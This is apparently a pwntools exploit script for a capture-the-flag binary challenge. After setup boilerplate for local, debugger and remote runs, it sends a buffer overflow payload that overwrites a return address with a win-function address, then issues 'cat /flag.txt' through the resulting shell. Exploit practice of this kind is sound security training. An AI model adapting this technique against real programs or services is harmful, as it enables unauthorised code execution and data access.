from pwn import *
from os import path

# This allows call arguments to change the start method
def start(argv=[], *a, **kw):
    if args.GDB:
        return gdb.debug([exe.path] + argv, aslr=ASLR, gdbscript=gdbscript, *a, **kw)
    elif args.REMOTE:
        if not IP or not PORT:
            print("The remote connection parameters have not been set.")
            exit(-1)
        return remote(IP, PORT, ssl=SSL, *a, **kw)
    else:
        return process([exe.path] + argv, aslr=ASLR, *a, **kw)
    
# This sets the pwntools logging level (error/warning/info/debug)
context.log_level = "error"
# This sets the terminal used for GDB
context.terminal = ["alacritty", "-e"]
# Using pwndbg
context.gdb_binary = "pwndbg"

# This tells GDB whether to use ASLR and sets the GDB commands
ASLR = False
gdbscript = """
continue
""".format(**locals())

# This finds the target binary
target = "build/challenge"
if not path.exists(target):
    print(f"Could not find the target binary: {target}")
    exit(-1)
exe = context.binary = ELF(target, checksec=False)

# This will automatically load the target libraries' symbols and patch it
# (to use the correct library and linker / to even work on NixOS)
libc_dir = "build/"
exe = context.binary = ELF.patch_custom_libraries(exe.path, libc_dir, suffix="_patched")
libc = exe.libc

# This sets the remote connection parameters
IP = "localhost"
PORT = 1337
SSL = False

# ===========================================================
#                    EXPLOIT FUNCTIONS
# ===========================================================

WIN = 0x4011d6 + 6

# ===========================================================
#                      EXPLOIT MAIN
# ===========================================================
if __name__ == "__main__":
    io = start()

    io.readuntil(b"> ")
    io.sendline(b"0" + b"A"*11 + p64(WIN))
    io.readuntil(b"Goodbye.\n")

    io.sendline(b"cat /flag.txt")
    print(io.recv().decode())
